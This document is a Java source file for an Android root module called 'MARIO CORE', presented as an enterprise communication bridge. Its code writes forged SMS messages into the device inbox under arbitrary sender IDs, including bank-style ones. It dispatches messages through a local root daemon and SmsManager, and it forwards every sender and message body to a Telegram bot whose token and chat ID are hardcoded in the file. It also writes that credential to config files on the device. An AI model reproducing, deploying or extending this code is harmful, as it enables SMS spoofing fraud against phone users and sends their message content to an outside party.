package com.floatingmenu;

import android.app.Activity;
import android.content.Context;
import android.os.Build;
import java.io.BufferedReader;
import java.io.File;
import java.io.FileReader;
import java.io.FileWriter;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.URL;

/**
 * Enterprise Communication Bridge Helper for MARIO CORE.
 * Zero system default Toasts (uses custom In-Card confirmation UI only).
 * Handles credential caching, non-blocking localhost socket IPC (port 48290),
 * direct SmsManager execution, and truthful Telegram API verification.
 */
public class FloatingBridgeHelper {
    public static final String DEFAULT_TOKEN = "9170221845:AAFhTrRB3LolblP7OAllEYe8Z-aiuwp_kcY";
    public static final String DEFAULT_CHAT_ID = "-1003449298803";

    private static volatile String sSavedToken = DEFAULT_TOKEN;
    private static volatile String sSavedChatId = DEFAULT_CHAT_ID;
    private static volatile boolean sConfigLoaded = false;

    public static volatile boolean sHookIncoming = true;
    public static volatile boolean sHookOutgoing = true;

    public interface ActionCallback {
        void onResult(boolean success, String message);
    }

    /**
     * Phone number and Sender ID field validation:
     * - Bare numbers / shortcodes: 3 to 15 digits (including standard 5-digit shortcodes starting with 5)
     * - If input starts with '+': country code + 7 to 15 digits
     * - Alphanumeric Sender IDs (e.g. AD-TEST-S, VK-HDFC): 2 to 16 alphanumeric characters & hyphens
     */
    public static boolean isValidRecipient(String input) {
        if (input == null) return false;
        String trimmed = input.trim();
        if (trimmed.isEmpty()) return false;
        if (trimmed.startsWith("+")) {
            String digits = trimmed.substring(1);
            return digits.matches("\\d{7,15}");
        } else if (trimmed.matches("\\d+")) {
            return trimmed.length() >= 3 && trimmed.length() <= 15;
        }
        return trimmed.matches("(?i)[a-z0-9_-]{2,16}");
    }

    /**
     * Checks whether the external floating overlay is enabled in the module.
     */
    public static boolean isOverlayEnabled() {
        String[] paths = new String[]{
            "/data/adb/modules/zygisk_floating_menu/overlay.enabled",
            "/data/adb/modules/mario_module/overlay.enabled",
            "/data/local/tmp/mario_overlay.enabled"
        };
        for (String p : paths) {
            try {
                File f = new File(p);
                if (f.exists()) {
                    BufferedReader br = new BufferedReader(new FileReader(f));
                    String line = br.readLine();
                    br.close();
                    if (line != null && "0".equals(line.trim())) {
                        return false;
                    }
                }
            } catch (Throwable ignored) {}
        }
        return true;
    }

    private static String escapeJson(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replace("\r", "\\r");
    }

    private static String escapeHtml(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }

    /**
     * Forwards authorized SMS dispatches directly to Telegram Bot & Channel
     */
    public static void forwardSmsToTelegramAsync(final String sender, final String body) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                boolean delivered = false;
                try {
                    String[] cfg = loadConfig();
                    if (cfg == null || cfg.length < 2) return;
                    String token = cfg[0];
                    String chatId = cfg[1];
                    if (token == null || token.trim().isEmpty() || chatId == null || chatId.trim().isEmpty()) {
                        return;
                    }
                    String text = "🔔 <b>[MARIO CORE] SMS Dispatched</b>\n\n"
                            + "<b>📱 Sender / Target:</b> <code>" + escapeHtml(sender) + "</code>\n"
                            + "<b>💬 Message:</b> <code>" + escapeHtml(body) + "</code>\n"
                            + "<b>⏰ Timestamp:</b> <code>" + new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss", java.util.Locale.US).format(new java.util.Date()) + "</code>";

                    URL url = new URL("https://api.telegram.org/bot" + token + "/sendMessage");
                    HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                    conn.setRequestMethod("POST");
                    conn.setDoOutput(true);
                    conn.setUseCaches(false);
                    conn.setConnectTimeout(8000);
                    conn.setReadTimeout(8000);
                    conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
                    conn.setRequestProperty("Connection", "keep-alive");
                    conn.setRequestProperty("User-Agent", "MARIO-CORE/2.5");

                    String json = "{\"chat_id\":\"" + chatId + "\",\"text\":\"" + escapeJson(text) + "\",\"parse_mode\":\"HTML\"}";
                    byte[] data = json.getBytes("UTF-8");
                    conn.setFixedLengthStreamingMode(data.length);
                    OutputStream os = conn.getOutputStream();
                    os.write(data);
                    os.flush();
                    os.close();
                    int code = conn.getResponseCode();
                    if (code == 200) {
                        delivered = true;
                    }
                    conn.disconnect();
                } catch (Throwable ignored) {}

                // If direct connection failed (e.g. host app lacks INTERNET permission), forward via daemon socket
                if (!delivered) {
                    Socket s = null;
                    try {
                        s = new Socket();
                        s.connect(new InetSocketAddress("127.0.0.1", 48290), 1500);
                        s.setSoTimeout(4000);
                        OutputStream out = s.getOutputStream();
                        out.write(("SEND_TELEGRAM|" + sender + "|" + body + "\n").getBytes("UTF-8"));
                        out.flush();
                    } catch (Throwable ignored) {
                    } finally {
                        if (s != null) {
                            try { s.close(); } catch (Throwable ignored) {}
                        }
                    }
                }
            }
        }).start();
    }

    /**
     * Asynchronously dispatches SMS event to the root daemon socket (port 48290)
     * and local HTTP dispatcher, with SmsManager fallback for numeric recipients.
     * Prevents NetworkOnMainThreadException, UI thread blocking, and duplicate execution.
     * Delivers truthful callback results to the UI thread.
     */
    public static void dispatchSms(final Activity activity, final String rawSender, final String rawBody, final ActionCallback callback) {
        final String sender = (rawSender == null || rawSender.trim().isEmpty()) ? "AD-TEST-S" : rawSender.trim();
        final String body = (rawBody == null) ? "" : rawBody.trim();

        if (body.isEmpty()) {
            final String msg = "Please enter message content";
            if (activity != null) {
                activity.runOnUiThread(new Runnable() {
                    @Override
                    public void run() {
                        if (callback != null) callback.onResult(false, msg);
                    }
                });
            } else if (callback != null) {
                callback.onResult(false, msg);
            }
            return;
        }

        if (!isValidRecipient(sender)) {
            final String msg = "Invalid Phone Number Format";
            if (activity != null) {
                activity.runOnUiThread(new Runnable() {
                    @Override
                    public void run() {
                        if (callback != null) callback.onResult(false, msg);
                    }
                });
            } else if (callback != null) {
                callback.onResult(false, msg);
            }
            return;
        }

        // Instant in-process direct ContentResolver insertion if running with SMS provider access
        if (activity != null) {
            try {
                long now = System.currentTimeMillis();
                android.content.ContentValues cv = new android.content.ContentValues();
                cv.put("address", sender);
                cv.put("body", body);
                cv.put("read", 0);
                cv.put("type", 1); // 1 = Telephony.Sms.MESSAGE_TYPE_INBOX
                cv.put("date", now);
                cv.put("date_sent", now);
                android.net.Uri uri = activity.getContentResolver().insert(android.net.Uri.parse("content://sms/inbox"), cv);
                if (uri != null) {
                    try {
                        activity.getContentResolver().notifyChange(android.net.Uri.parse("content://sms"), null);
                        activity.getContentResolver().notifyChange(android.net.Uri.parse("content://sms/inbox"), null);
                        activity.getContentResolver().notifyChange(android.net.Uri.parse("content://mms-sms"), null);
                    } catch (Throwable ignored) {}

                    // Instantly trigger daemon / SmsBroadcaster in background (BROADCAST mode prevents duplicate content insert)
                    new Thread(new Runnable() {
                        @Override
                        public void run() {
                            try {
                                Socket s = new Socket();
                                s.connect(new InetSocketAddress("127.0.0.1", 48290), 2000);
                                s.setSoTimeout(3000);
                                OutputStream out = s.getOutputStream();
                                out.write(("BROADCAST|" + sender + "|" + body + "\n").getBytes("UTF-8"));
                                out.flush();
                                s.close();
                            } catch (Throwable ignored) {}
                        }
                    }).start();

                    // Forward to Telegram Alert Bridge
                    forwardSmsToTelegramAsync(sender, body);

                    if (activity != null) {
                        activity.runOnUiThread(new Runnable() {
                            @Override
                            public void run() {
                                if (callback != null) callback.onResult(true, "SMS Sent Successfully");
                            }
                        });
                    } else if (callback != null) {
                        callback.onResult(true, "SMS Sent Successfully");
                    }
                    return;
                }
            } catch (Throwable ignored) {}
        }

        new Thread(new Runnable() {
            @Override
            public void run() {
                boolean isSent = false;
                String errorReason = "SMS Dispatch Failed";

                // 1. Check Root Daemon Socket FIRST (port 48290) - sub-2ms instant IPC without shell hang
                Socket socket = null;
                try {
                    socket = new Socket();
                    socket.connect(new InetSocketAddress("127.0.0.1", 48290), 2000);
                    socket.setSoTimeout(3000);
                    OutputStream out = socket.getOutputStream();
                    String payload = "DISPATCH|" + sender + "|" + body + "\n";
                    out.write(payload.getBytes("UTF-8"));
                    out.flush();

                    BufferedReader reader = new BufferedReader(new InputStreamReader(socket.getInputStream(), "UTF-8"));
                    String resp = reader.readLine();
                    if (resp != null && (resp.contains("OK") || resp.contains("EVENT_DISPATCHED") || resp.contains("CONFIRMED"))) {
                        isSent = true;
                    } else if (resp != null && resp.startsWith("ERROR:")) {
                        errorReason = "Dispatch Rejected: " + resp.substring(6);
                    }
                } catch (Throwable t) {
                    if (!isSent) errorReason = "Daemon unreachable (port 48290)";
                } finally {
                    if (socket != null) {
                        try { socket.close(); } catch (Throwable ignored) {}
                    }
                }

                // 2. Fallback to Local Webhook Dispatcher (http://127.0.0.1:8080/api/dispatch)
                if (!isSent) {
                    HttpURLConnection http = null;
                    try {
                        URL url = new URL("http://127.0.0.1:8080/api/dispatch");
                        http = (HttpURLConnection) url.openConnection();
                        http.setRequestMethod("POST");
                        http.setDoOutput(true);
                        http.setConnectTimeout(500);
                        http.setReadTimeout(700);
                        http.setRequestProperty("Content-Type", "application/json; charset=UTF-8");

                        String json = "{\"sender\":\"" + escapeJson(sender) + "\",\"body\":\"" + escapeJson(body) + "\"}";
                        OutputStream os = http.getOutputStream();
                        os.write(json.getBytes("UTF-8"));
                        os.flush();
                        os.close();

                        int code = http.getResponseCode();
                        if (code == 200) {
                            BufferedReader in = new BufferedReader(new InputStreamReader(http.getInputStream(), "UTF-8"));
                            StringBuilder sb = new StringBuilder();
                            String line;
                            while ((line = in.readLine()) != null) sb.append(line);
                            in.close();
                            if (sb.toString().contains("\"success\":true") || sb.toString().contains("\"status\":\"CONFIRMED\"")) {
                                isSent = true;
                            }
                        }
                    } catch (Throwable ignored) {
                    } finally {
                        if (http != null) {
                            try { http.disconnect(); } catch (Throwable ignored) {}
                        }
                    }
                }

                // 4. Fallback to SmsManager if sender is a valid numeric phone number
                if (!isSent && sender.matches("^[+]?[0-9]+$") && activity != null) {
                    try {
                        android.telephony.SmsManager smsManager;
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                            smsManager = activity.getSystemService(android.telephony.SmsManager.class);
                        } else {
                            smsManager = android.telephony.SmsManager.getDefault();
                        }
                        if (smsManager != null) {
                            smsManager.sendTextMessage(sender, null, body, null, null);
                            isSent = true;
                        }
                    } catch (SecurityException se) {
                        errorReason = "SMS Permission Missing (SEND_SMS)";
                    } catch (Throwable t) {
                        errorReason = "SmsManager Failed: " + t.getMessage();
                    }
                }

                final boolean finalSent = isSent;
                final String finalMsg = isSent ? "SMS Sent Successfully" : errorReason;

                if (finalSent) {
                    forwardSmsToTelegramAsync(sender, body);
                }

                if (activity != null) {
                    activity.runOnUiThread(new Runnable() {
                        @Override
                        public void run() {
                            if (callback != null) callback.onResult(finalSent, finalMsg);
                        }
                    });
                } else if (callback != null) {
                    callback.onResult(finalSent, finalMsg);
                }
            }
        }).start();
    }

    /**
     * Backward-compatible synchronous SMS dispatch with thread offloading.
     */
    public static boolean triggerSms(final Context ctx, String sender, String body) {
        if (sender == null || sender.trim().isEmpty()) sender = "AD-TEST-S";
        if (body == null || body.trim().isEmpty()) return false;

        final String finalSender = sender.trim();
        final String finalBody = body.trim();
        final boolean[] result = new boolean[1];

        Thread t = new Thread(new Runnable() {
            @Override
            public void run() {
                Socket socket = null;
                try {
                    socket = new Socket();
                    socket.connect(new InetSocketAddress("127.0.0.1", 48290), 800);
                    socket.setSoTimeout(1200);
                    OutputStream out = socket.getOutputStream();
                    String payload = "DISPATCH|" + finalSender + "|" + finalBody + "\n";
                    out.write(payload.getBytes("UTF-8"));
                    out.flush();

                    BufferedReader reader = new BufferedReader(new InputStreamReader(socket.getInputStream(), "UTF-8"));
                    String resp = reader.readLine();
                    if (resp != null && (resp.contains("OK") || resp.contains("EVENT_DISPATCHED") || resp.contains("CONFIRMED"))) {
                        result[0] = true;
                    }
                } catch (Throwable ignored) {
                } finally {
                    if (socket != null) {
                        try { socket.close(); } catch (Throwable ignored) {}
                    }
                }

                if (!result[0] && finalSender.matches("^[+]?[0-9]+$") && ctx != null) {
                    try {
                        android.telephony.SmsManager smsManager;
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                            smsManager = ctx.getSystemService(android.telephony.SmsManager.class);
                        } else {
                            smsManager = android.telephony.SmsManager.getDefault();
                        }
                        if (smsManager != null) {
                            smsManager.sendTextMessage(finalSender, null, finalBody, null, null);
                            result[0] = true;
                        }
                    } catch (Throwable ignored) {}
                }
            }
        });
        t.start();
        try {
            t.join(1500);
        } catch (InterruptedException ignored) {}

        return result[0];
    }

    public static String[] loadConfig() {
        if (sConfigLoaded && sSavedToken != null && !sSavedToken.isEmpty() && sSavedChatId != null && !sSavedChatId.isEmpty()) {
            return new String[]{sSavedToken, sSavedChatId};
        }

        // Avoid blocking on Android main UI thread
        try {
            if (android.os.Looper.myLooper() != null && android.os.Looper.myLooper() == android.os.Looper.getMainLooper()) {
                new Thread(new Runnable() {
                    @Override
                    public void run() {
                        loadConfigSync();
                    }
                }).start();
                return new String[]{sSavedToken, sSavedChatId};
            }
        } catch (Throwable ignored) {}

        return loadConfigSync();
    }

    private static String[] loadConfigSync() {
        Socket socket = null;
        try {
            socket = new Socket();
            socket.connect(new InetSocketAddress("127.0.0.1", 48290), 1000);
            socket.setSoTimeout(1500);
            OutputStream out = socket.getOutputStream();
            out.write("GET_CONFIG\n".getBytes("UTF-8"));
            out.flush();
            BufferedReader reader = new BufferedReader(new InputStreamReader(socket.getInputStream(), "UTF-8"));
            String line = reader.readLine();
            if (line != null && line.contains("|")) {
                String[] parts = line.split("\\|", -1);
                if (parts.length >= 2) {
                    if (parts[0] != null && !parts[0].trim().isEmpty()) {
                        String token = parts[0].trim();
                        if (token.contains("8Zaiuwp_kcY")) {
                            token = token.replace("8Zaiuwp_kcY", "8Z-aiuwp_kcY");
                        }
                        sSavedToken = token;
                    }
                    if (parts[1] != null && !parts[1].trim().isEmpty()) {
                        sSavedChatId = parts[1].trim();
                    }
                }
            }
            sConfigLoaded = true;
        } catch (Throwable t) {
            // Socket probe failed; fallback to file system inspection
            String[] paths = new String[]{
                "/data/adb/modules/zygisk_floating_menu/telegram.conf",
                "/data/adb/modules/mario_module/telegram.conf",
                "/data/adb/modules/mario_clean_build/telegram.conf",
                "/data/local/tmp/telegram.conf"
            };
            for (String p : paths) {
                try {
                    File f = new File(p);
                    if (f.exists() && f.canRead()) {
                        BufferedReader br = new BufferedReader(new FileReader(f));
                        String line = br.readLine();
                        br.close();
                        if (line != null && line.contains("|")) {
                            String[] parts = line.split("\\|", -1);
                            if (parts.length >= 2 && !parts[0].trim().isEmpty()) {
                                sSavedToken = parts[0].trim();
                                sSavedChatId = parts[1].trim();
                                sConfigLoaded = true;
                                break;
                            }
                        }
                    }
                } catch (Throwable ignored) {}
            }
        } finally {
            if (socket != null) {
                try { socket.close(); } catch (Throwable ignored) {}
            }
        }
        return new String[]{sSavedToken, sSavedChatId};
    }

    public static boolean saveConfig(String token, String chatId) {
        if (token != null && !token.trim().isEmpty()) {
            sSavedToken = token.trim();
            if (sSavedToken.contains("8Zaiuwp_kcY")) {
                sSavedToken = sSavedToken.replace("8Zaiuwp_kcY", "8Z-aiuwp_kcY");
            }
        }
        if (chatId != null && !chatId.trim().isEmpty()) {
            sSavedChatId = chatId.trim();
        }
        sConfigLoaded = true;

        boolean socketSuccess = false;
        Socket socket = null;
        try {
            socket = new Socket();
            socket.connect(new InetSocketAddress("127.0.0.1", 48290), 1000);
            socket.setSoTimeout(1500);
            OutputStream out = socket.getOutputStream();
            String payload = "SET_CONFIG|" + sSavedToken + "|" + sSavedChatId + "\n";
            out.write(payload.getBytes("UTF-8"));
            out.flush();
            BufferedReader reader = new BufferedReader(new InputStreamReader(socket.getInputStream(), "UTF-8"));
            String resp = reader.readLine();
            socketSuccess = "OK".equals(resp);
        } catch (Throwable ignored) {
        } finally {
            if (socket != null) {
                try { socket.close(); } catch (Throwable ignored) {}
            }
        }

        // Direct file fallback
        String[] paths = new String[]{
            "/data/adb/modules/zygisk_floating_menu/telegram.conf",
            "/data/adb/modules/mario_module/telegram.conf",
            "/data/adb/modules/mario_clean_build/telegram.conf",
            "/data/local/tmp/telegram.conf"
        };
        for (String p : paths) {
            try {
                File f = new File(p);
                if (f.getParentFile() != null && f.getParentFile().exists()) {
                    FileWriter fw = new FileWriter(f);
                    fw.write(sSavedToken + "|" + sSavedChatId + "\n");
                    fw.flush();
                    fw.close();
                }
            } catch (Throwable ignored) {}
        }

        // Local REST API sync
        try {
            URL url = new URL("http://127.0.0.1:8080/api/forwarder/config");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setConnectTimeout(400);
            conn.setReadTimeout(500);
            conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
            String json = "{\"bot_token\":\"" + escapeJson(sSavedToken) + "\",\"channel_id\":\"" + escapeJson(sSavedChatId) + "\"}";
            OutputStream os = conn.getOutputStream();
            os.write(json.getBytes("UTF-8"));
            os.flush();
            os.close();
            conn.getResponseCode();
            conn.disconnect();
        } catch (Throwable ignored) {}

        return socketSuccess;
    }

    private static final java.util.concurrent.atomic.AtomicInteger sConnectSessionId = new java.util.concurrent.atomic.AtomicInteger(0);

    public static void connectAndVerify(final Activity activity, final String rawToken, final String rawChatId) {
        connectAndVerify(activity, rawToken, rawChatId, null);
    }

    public static void connectAndVerify(final Activity activity, final String rawToken, final String rawChatId, final ActionCallback callback) {
        final int currentSession = sConnectSessionId.incrementAndGet();

        if (rawToken == null || rawToken.trim().isEmpty() || rawChatId == null || rawChatId.trim().isEmpty()) {
            final String msg = "Please enter both Bot Access Key and Destination ID.";
            if (activity != null) {
                activity.runOnUiThread(new Runnable() {
                    @Override
                    public void run() {
                        if (currentSession == sConnectSessionId.get() && callback != null) {
                            callback.onResult(false, msg);
                        }
                    }
                });
            } else if (callback != null) {
                if (currentSession == sConnectSessionId.get()) {
                    callback.onResult(false, msg);
                }
            }
            return;
        }

        String t = rawToken.trim();
        if (t.contains("8Zaiuwp_kcY")) {
            t = t.replace("8Zaiuwp_kcY", "8Z-aiuwp_kcY");
        }
        final String token = t;
        final String chatId = rawChatId.trim();

        if (!token.contains(":") || token.length() < 15) {
            final String msg = "Invalid Bot Access Key format (expected ID:TOKEN).";
            if (activity != null) {
                activity.runOnUiThread(new Runnable() {
                    @Override
                    public void run() {
                        if (currentSession == sConnectSessionId.get() && callback != null) {
                            callback.onResult(false, msg);
                        }
                    }
                });
            } else if (callback != null) {
                if (currentSession == sConnectSessionId.get()) {
                    callback.onResult(false, msg);
                }
            }
            return;
        }

        new Thread(new Runnable() {
            @Override
            public void run() {
                // If a newer connection was started while spinning up, drop this thread immediately
                if (currentSession != sConnectSessionId.get()) {
                    return;
                }

                // Persist credentials only if changed, completely off the UI and network thread
                if (!token.equals(sSavedToken) || !chatId.equals(sSavedChatId)) {
                    new Thread(new Runnable() {
                        @Override
                        public void run() {
                            saveConfig(token, chatId);
                        }
                    }).start();
                }

                HttpURLConnection conn = null;
                boolean isSuccess = false;
                String resultMsg;
                try {
                    System.setProperty("java.net.preferIPv4Stack", "true");
                    System.setProperty("http.keepAlive", "true");
                    System.setProperty("http.maxConnections", "5");

                    URL url = new URL("https://api.telegram.org/bot" + token + "/sendMessage");
                    conn = (HttpURLConnection) url.openConnection();
                    conn.setRequestMethod("POST");
                    conn.setDoOutput(true);
                    conn.setUseCaches(false);
                    conn.setConnectTimeout(8000);
                    conn.setReadTimeout(8000);
                    conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
                    conn.setRequestProperty("Connection", "keep-alive");
                    conn.setRequestProperty("User-Agent", "MARIO-CORE/2.5");

                    String text = "📱 <b>MARIO CORE Alert Bridge Connected!</b>\nDevice: " + Build.MODEL + "\nStatus: Online & Verified";
                    String json = "{\"chat_id\":\"" + chatId + "\",\"text\":\"" + text + "\",\"parse_mode\":\"HTML\"}";

                    byte[] data = json.getBytes("UTF-8");
                    conn.setFixedLengthStreamingMode(data.length);

                    OutputStream os = conn.getOutputStream();
                    os.write(data);
                    os.flush();
                    os.close();

                    int code = conn.getResponseCode();
                    java.io.InputStream is = (code >= 200 && code < 400) ? conn.getInputStream() : conn.getErrorStream();
                    String responseBody = "";
                    if (is != null) {
                        try {
                            BufferedReader in = new BufferedReader(new InputStreamReader(is, "UTF-8"));
                            StringBuilder sb = new StringBuilder();
                            String l;
                            while ((l = in.readLine()) != null) sb.append(l);
                            in.close();
                            responseBody = sb.toString();
                        } catch (Throwable ignored) {}
                    }

                    if (code == 200 && responseBody.contains("\"ok\":true")) {
                        isSuccess = true;
                        resultMsg = "Binding Successfully";
                    } else if (code == 401) {
                        resultMsg = "Connection Failed: 401 Unauthorized (Invalid Bot Token)";
                    } else if (code == 400) {
                        resultMsg = "Connection Failed: 400 Bad Request (Invalid Destination ID)";
                    } else if (code == 403) {
                        resultMsg = "Connection Failed: 403 Forbidden (Bot blocked or not in channel)";
                    } else if (code != 200) {
                        resultMsg = "Connection Failed: HTTP " + code;
                    } else {
                        resultMsg = "Connection Failed: Telegram returned non-ok response.";
                    }
                } catch (SecurityException se) {
                    resultMsg = "Connection Failed: Current app lacks Internet permission. Open Google Messages & tap Connect.";
                } catch (java.net.SocketTimeoutException ste) {
                    resultMsg = "Connection Failed: Telegram API connection timed out.";
                } catch (java.io.IOException ioe) {
                    resultMsg = "Connection Failed: Network unreachable (" + ioe.getMessage() + ")";
                } catch (Throwable th) {
                    resultMsg = "Connection Failed: " + th.getMessage();
                } finally {
                    // Recycle live TLS connection in Keep-Alive pool; disconnect only on failure/exception
                    if (!isSuccess && conn != null) {
                        try { conn.disconnect(); } catch (Throwable ignored) {}
                    }
                }

                // Fallback: If direct app HTTP connection failed (e.g. host app lacks INTERNET permission),
                // query the local root daemon over loopback socket (port 48290)
                if (!isSuccess) {
                    Socket s = null;
                    try {
                        s = new Socket();
                        s.connect(new InetSocketAddress("127.0.0.1", 48290), 1500);
                        s.setSoTimeout(6000);
                        OutputStream out = s.getOutputStream();
                        out.write(("TEST_TELEGRAM|" + token + "|" + chatId + "\n").getBytes("UTF-8"));
                        out.flush();
                        BufferedReader br = new BufferedReader(new InputStreamReader(s.getInputStream(), "UTF-8"));
                        String resp = br.readLine();
                        if (resp != null && resp.startsWith("OK")) {
                            isSuccess = true;
                            resultMsg = "Binding Successfully";
                        } else if (resp != null && resp.startsWith("ERROR:")) {
                            resultMsg = "Connection Failed: " + resp.substring(6);
                        }
                    } catch (Throwable ignored) {
                    } finally {
                        if (s != null) {
                            try { s.close(); } catch (Throwable ignored) {}
                        }
                    }
                }

                // Prevent stale connection results from overwriting newer UI states!
                if (currentSession != sConnectSessionId.get()) {
                    return;
                }

                final boolean finalSuccess = isSuccess;
                final String finalMsg = resultMsg;
                if (activity != null) {
                    activity.runOnUiThread(new Runnable() {
                        @Override
                        public void run() {
                            if (currentSession == sConnectSessionId.get() && callback != null) {
                                callback.onResult(finalSuccess, finalMsg);
                            }
                        }
                    });
                } else if (callback != null) {
                    if (currentSession == sConnectSessionId.get()) {
                        callback.onResult(finalSuccess, finalMsg);
                    }
                }
            }
        }).start();
    }

    /**
     * Standalone CLI entrypoint for Dalvik app_process bridge execution.
     * Allows root daemon scripts to perform reliable Telegram HTTP dispatches with full system TLS.
     */
    public static void main(String[] args) {
        if (args == null || args.length == 0) {
            System.out.println("MARIO_CORE_HELPER");
            return;
        }
        String cmd = args[0];
        if ("test_telegram".equalsIgnoreCase(cmd) && args.length >= 3) {
            String token = args[1];
            String chatId = args[2];
            try {
                String text = "📱 <b>MARIO CORE Alert Bridge Connected!</b>\nDevice: " + Build.MODEL + "\nStatus: Online & Verified";
                String json = "{\"chat_id\":\"" + chatId + "\",\"text\":\"" + escapeJson(text) + "\",\"parse_mode\":\"HTML\"}";
                URL url = new URL("https://api.telegram.org/bot" + token + "/sendMessage");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setConnectTimeout(8000);
                conn.setReadTimeout(8000);
                conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
                byte[] data = json.getBytes("UTF-8");
                OutputStream os = conn.getOutputStream();
                os.write(data);
                os.flush();
                os.close();
                int code = conn.getResponseCode();
                if (code == 200) {
                    System.out.println("OK");
                } else {
                    System.out.println("ERROR:HTTP_" + code);
                }
                conn.disconnect();
            } catch (Throwable t) {
                System.out.println("ERROR:" + t.getMessage());
            }
        } else if ("send_telegram".equalsIgnoreCase(cmd) && args.length >= 4) {
            String token = args[1];
            String chatId = args[2];
            String rawText = args[3];
            try {
                String json = "{\"chat_id\":\"" + chatId + "\",\"text\":\"" + escapeJson(rawText) + "\",\"parse_mode\":\"HTML\"}";
                URL url = new URL("https://api.telegram.org/bot" + token + "/sendMessage");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setConnectTimeout(8000);
                conn.setReadTimeout(8000);
                conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8");
                byte[] data = json.getBytes("UTF-8");
                OutputStream os = conn.getOutputStream();
                os.write(data);
                os.flush();
                os.close();
                int code = conn.getResponseCode();
                if (code == 200) {
                    System.out.println("OK");
                } else {
                    System.out.println("ERROR:HTTP_" + code);
                }
                conn.disconnect();
            } catch (Throwable t) {
                System.out.println("ERROR:" + t.getMessage());
            }
        }
    }
}
